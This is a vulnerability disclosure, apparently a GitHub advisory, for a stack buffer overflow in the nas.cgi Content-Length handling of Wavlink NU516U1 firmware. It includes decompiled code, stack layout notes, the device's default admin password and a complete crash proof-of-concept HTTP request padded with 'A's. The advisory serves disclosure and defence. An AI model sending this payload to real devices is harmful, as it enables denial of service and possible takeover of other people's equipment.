# Stack-based Buffer Overflow Vulnerability via `Content-Length` in `ftext` Main Entry Function of `nas.cgi` Component on Wavlink NU516U1 (V260227)

### Vulnerability Overview

- **Vendor:** Wavlink
- **Product:** NU516U1
- **Affected Version:** WINSTAR_NU516U1-WO-A-2026-02-27-2fcf6ae-mt7628-squashfs-sysupgrade (Firmware Version: M16U1_V260227) **[Latest Version]**
- **Vulnerability Type:** Stack-based Buffer Overflow (CWE-121)
- **Product Purpose:** USB Printer Server
- **Firmware Download Link:** https://docs.wavlink.xyz/Firmware/?category=USB+Printer+Server&model=WL-NU516U1-A
- **Vulnerability Entry Point:** `/cgi-bin/nas.cgi` component
- **Default Login Password:** admin

### Vulnerability Basic Information

- **Vulnerable Function:** `ftext` (i.e., the main entry parsing function of the `nas.cgi` program)
- **Vulnerability Point:** `fgets(v11, n2, stdin);`
- **Trigger Parameter:** The `Content-Length` field in the HTTP request header and the corresponding ultra-long POST request body.
- **Prerequisites:** Very low. The vulnerability occurs during the initial HTTP request body reading phase of the program, prior to specific business logic and deeper execution branches.

### Vulnerability Description

In the latest firmware of the Wavlink NU516U1 router, a severe security flaw exists in the `ftext` main entry function of the `/cgi-bin/nas.cgi` component. When attempting to read the HTTP POST request body, the program fails to perform any effective bounds checking on the input length.

Specifically, the program allocates a fixed-size buffer `v11` of 516 bytes on the stack. Subsequently, the program retrieves the environment variable `CONTENT_LENGTH` (which is completely controlled by the `Content-Length` field in the client's HTTP request header) and converts it into an integer `n2`. Following this, the program directly calls `fgets(v11, n2, stdin)`, attempting to read data of length `n2` from standard input and store it into `v11`.

Because the program completely trusts the `Content-Length` provided by the attacker, when an attacker declares a value greater than 516 (e.g., 2000) in the request header and appends malicious data of the corresponding length in the request body, the `fgets` function will unrestrictedly write excess data into the 516-byte stack space. This will instantly break through the buffer boundary, submerge the saved registers on the stack frame, and precisely overwrite the return address (`$ra`). Consequently, the program's execution flow is hijacked, allowing the attacker to achieve Remote Code Execution (RCE).

### Vulnerable Code Snippet (`ftext` Function)

```
int __fastcall ftext(int argc, const char **argv, const char **envp)
{
  // ... [Variable declarations omitted] ...
  _BYTE v11[516]; // [sp+20h] [-204h] BYREF  <--- [Stack Buffer Definition]: Only 516 bytes allocated
 
  // ... [Initialization and partial preliminary logic] ...
    if ( sub_403220() )
    {
      env = (char *)getenv("CONTENT_LENGTH"); // Retrieves attacker-controlled Content-Length
      if ( !env )
        env = "";
      n2 = strtol(env, 0, 10) + 1;            // Converts to integer n2
      if ( n2 < 2 )
      {
        fprintf(stderr, "%s: get no data!\n", "main");
        return -1;
      }
      memset(v11, 0, 512);                    // Clears the first 512 bytes
      
      // [Fatal Vulnerability Trigger Point]:
      // Directly uses attacker-controlled n2 as the read length to write into the fixed 516-byte buffer v11
      fgets(v11, n2, stdin);                  
      
      v9 = sub_40386C("page", v11, 0);
      // ... [Subsequent routing dispatch logic] ...
```

### Memory Layout and Overwrite Path

**1. Normal Stack Layout (From Low Address to High Address)**

| **Stack Offset** | **Variable / Content** | **Size**  | **Description**                                              |
| ---------------- | ---------------------- | --------- | ------------------------------------------------------------ |
| `$sp + 0x20`     | `v11`                  | 516 Bytes | **Vulnerability starting point**, stack space preset to store the HTTP request body. |
| ...              | Other Variables        | Various   | Local variables and pointer backup area.                     |
| `$sp + Frame`    | Saved `$ra`            | 4 Bytes   | Backup of the function return address register.              |

**2. Overflow Overwrite Path**

When an attacker sends `Content-Length: 2032` and fills the request body with a massive number of characters (e.g., `A`):

- The first 516 bytes of data completely fill the `v11` buffer.
- The subsequent 1500+ bytes of data continue to be written continuously towards higher addresses, unimpeded, penetrating the entire stack frame.
- The massive amount of padding characters ultimately overwrites the `$ra` at the top. Since this is an extremely early crash, subsequent `page` parsing or other function calls will access invalid memory, or directly jump to `0x41414141` when `ftext` returns, triggering a Segmentation Fault. The Web server will catch this exception and return an HTTP 500 error.

### Vulnerability Verification Packet (Crash PoC)

By sending the following carefully constructed HTTP request, this stack overflow vulnerability can be stably triggered. This packet spoofs the `Content-Length` to an ultra-large value and places corresponding overloaded data in the request body.

*Note: A valid Cookie must be set in the HTTP request to trigger the vulnerability.*

```
POST /cgi-bin/nas.cgi HTTP/1.1
Host: usblogin.link
Content-Length: 2032
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://usblogin.link
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8
Referer: http://192.168.10.3/html/firewall.shtml
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: session=1221303219
Connection: close

page=nas&AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```
<img width="1206" height="1040" alt="image" src="https://github.com/user-attachments/assets/d09492d1-a843-4f88-a599-1d9048d0acf7" />

